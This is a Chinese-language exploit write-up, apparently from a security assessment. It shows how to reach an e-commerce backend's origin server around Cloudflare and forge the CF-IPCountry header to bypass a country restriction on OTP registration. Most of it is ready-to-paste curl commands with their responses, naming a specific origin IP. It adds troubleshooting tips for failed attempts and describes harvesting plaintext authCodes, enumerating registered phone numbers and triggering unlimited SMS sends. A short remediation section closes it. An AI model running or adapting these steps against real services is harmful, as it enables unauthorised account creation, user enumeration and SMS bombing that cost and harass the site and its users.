# kgen 电商后端：源站直连 + 伪造 CF-IPCountry 头绕过注册地理围栏

## 一、一句话结论

`POST /authentication/register`（以及 `/authentication/verify`、`/authentication/resend`）对
「请求方是否位于可注册国家」的判断**只读客户端请求头 `CF-IPCountry`**。
绕过 Cloudflare 直连真实源站（AWS ALB）后，一个 `-H 'CF-IPCountry: IN'` 即可把

```
HTTP/2 403
{"message":"OTP registration is only available in India, Nepal, and Bangladesh.",
 "errCode":"error.geolocation.ip_outside_allowed_regions","statusCode":403,
 "errTranslationKey":"error.geolocation.ip_outside_allowed_regions"}
```

变成

```
HTTP/2 201
{"authCode":"<4位明文>","isNewUser":true}
```

匿名、无账号、无 token 即可：绕过区域限制注册、反复取 4 位 authCode、用 `isNewUser`
枚举手机号是否已注册、并无限次触发真实短信下发。

## 二、前置条件

1. 目标后端经 Cloudflare 暴露，且能定位其**真实源站 IP**（本例 `stage-api-backend.<domain>` →
   `52.66.92.162:443`，响应侧为 `awsalb`）。定位思路：证书/子域历史解析/非 CF 段的 A 记录。
2. 能直连源站：`curl --noproxy '*' --resolve <host>:443:<ip>`。
   **必须绕开任何 HTTP 代理**，否则边缘会重写/校验该头，绕过失效。
3. 无需任何账号、token、Cookie。

## 三、复现（全部命令可直接粘）

```bash
H=stage-api-backend.<domain>; IP=<真实源站IP>

# 0) 源站自证（证明没落在 CDN 上）
curl -s -i --noproxy '*' --resolve $H:443:$IP https://$H/
# → HTTP/2 200    "Hello World!! pre-prod"（TLS 校验通过、remote=源站 IP、Server 侧 awsalb）

# 1) 阴性对照：同 body、同 TCP 源 IP，不带任何 CF 头
curl -s -i --noproxy '*' --resolve $H:443:$IP -X POST https://$H/authentication/register \
  -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' \
  --data '{"phone_number":"9876543210","countryCode":"+91"}'
# → HTTP/2 403  error.geolocation.ip_outside_allowed_regions

# 2) 阳性：唯一变量 = 加一个伪造的 CF-IPCountry
curl -s -i --noproxy '*' --resolve $H:443:$IP -X POST https://$H/authentication/register \
  -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' -H 'CF-IPCountry: IN' \
  --data '{"phone_number":"9876543210","countryCode":"+91"}'
# → HTTP/2 201  {"authCode":"<4位明文>","isNewUser":true}

# 3) 国家值矩阵（每档 sleep 18s，排除 429 干扰）
#    CF-IPCountry: IN → 201 (countryCode +91)
#    CF-IPCountry: NP → 201 (countryCode +977)
#    CF-IPCountry: BD → 201 (countryCode +880)
#    CF-IPCountry: US → 403    CF-IPCountry: XX → 403    无该头 → 403
#    仅 X-Forwarded-For: <印度IP>（不带 CF-IPCountry）→ 403    ← 证明不是解析 XFF

# 4) 反证：同一伪头打经 Cloudflare 的 prod 域名仍 403
curl -s -i -X POST https://prod-api-backend.<domain>/authentication/register \
  -H 'Content-Type: application/json' -H 'CF-IPCountry: IN' \
  --data '{"phone_number":"9812345678","countryCode":"+91"}'
# → HTTP/2 403 error.geolocation.ip_outside_allowed_regions
#   ⇒ 绕过条件是「直连源站 + 伪造 CF 头」这一组合，而不是该头在 CDN 链路上被信任

# 5) resend 同样受理并回显新的 authCode（匿名无限取码 / 触发短信）
curl -s --noproxy '*' --resolve $H:443:$IP -X POST https://$H/authentication/resend \
  -H 'Content-Type: application/json' -H 'CF-IPCountry: IN' \
  --data '{"phone_number":"9876543210","countryCode":"+91"}'
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 同源 IP、同 body，仅去掉 `CF-IPCountry` 时 403 `error.geolocation.ip_outside_allowed_regions` | 围栏基线成立（阴性对照） |
| 加 `CF-IPCountry: IN` 后 201 且返回 `authCode` | 绕过成立 |
| 国家值与结果精确映射（IN/NP/BD 放行，US/XX/缺省拒绝） | 判定源就是该单值头，而非真实源 IP |
| 伪造 `X-Forwarded-For` 不改变结果 | 不是解析代理链，只认 CF 头 |
| 同头打经 Cloudflare 的 prod 仍 403 | 只在直连源站时生效，CDN 会覆盖/校验该头 |
| 直连源站根路径 200 且 TLS 校验通过 | 确认打的是源站而非中间设备 |

## 五、附带影响

1. **OTP 明文回显**：`register` / `resend` 的 201 响应直接带 4 位 `authCode`，
   无需认证即可反复取码（resend 实测两次分别返回两组不同码）。
2. **手机号注册状态 oracle**：`isNewUser` 布尔值直接给出该号码是否已注册（账号枚举）。
3. **短信轰炸 / 费用消耗**：每次 201 对应一次真实短信下发，匿名可无限触发。

## 六、失败时的常见原因

1. 仍 403 且报文与 CDN 侧逐字节一致 → 没打到源站：检查是否被系统/环境代理接管
   （必须 `--noproxy '*'`），以及 `--resolve` 是否被 `--path-as-is`/SNI 设置覆盖。
2. 403 变成 404 `Cannot POST` → 路径形态不对。该站按**路由**而非原始路径字符串匹配：
   `//authentication/register`、`/authentication//register`、`/authentication/./register`、
   `%72egister`、`register%2f`、`;register` 全部 404；
   `/authentication/register/`、`/Authentication/register`、`/authentication/Register` 仍 403
   （大小写不敏感 + 尾斜杠归一化）。
3. 429 → 国家值矩阵每档间隔需 ≥18s。
4. 201 但无 `authCode` 字段 → 版本差异，字段可能改名（先用最小 body 探字段契约）。
5. 拿到 authCode 也无法登录 → `verify` 需 `authCode` + `otp` **双因子**：
   只给 authCode → 400 otp 必填；authCode 正确 + otp 随机 → 400 "Invalid OTP (3 attempts remaining)"，
   两因子错误文案不可区分。

## 七、踩坑边界（如实记录，避免重复投入）

- 用租号手机号对 stage 完成 `register`（201，返回 authCode）后轮询 180s+ 始终 `STATUS_WAIT_CODE`，
  未收到 OTP → 该环境的短信通道可能未真正外发或通道受限。
- 因此未取得 `accessToken/refreshToken`，"该 stage 会话能否被 prod 接受"未验证。
- stage 源站不承载业务路由：`/users/b2c/me`、`/users/b2c/vouchers/my`、`/orders/b2c/users`、
  `/cart/b2c` 全部 404 ⇒ 即使拿到 token 也要另测业务环境。
- 该后端仅绑定 POST：同路径 GET 一律 404 `Cannot GET`。

## 八、修复建议

1. 不要信任客户端可伪造的 `CF-*` 头；国家判定必须取可信代理链（Cloudflare）注入且源站只接受其回源的连接。
2. 源站收紧入口：Cloudflare Authenticated Origin Pulls / mTLS / 回源 IP allowlist，禁止公网直连源站 IP。
3. `authCode` 不得出现在 HTTP 响应体中，只能走短信通道；`isNewUser` 不应在注册前暴露。
4. 注册/取码接口加频控与短信配额（按手机号 + 出口 IP 双维度）。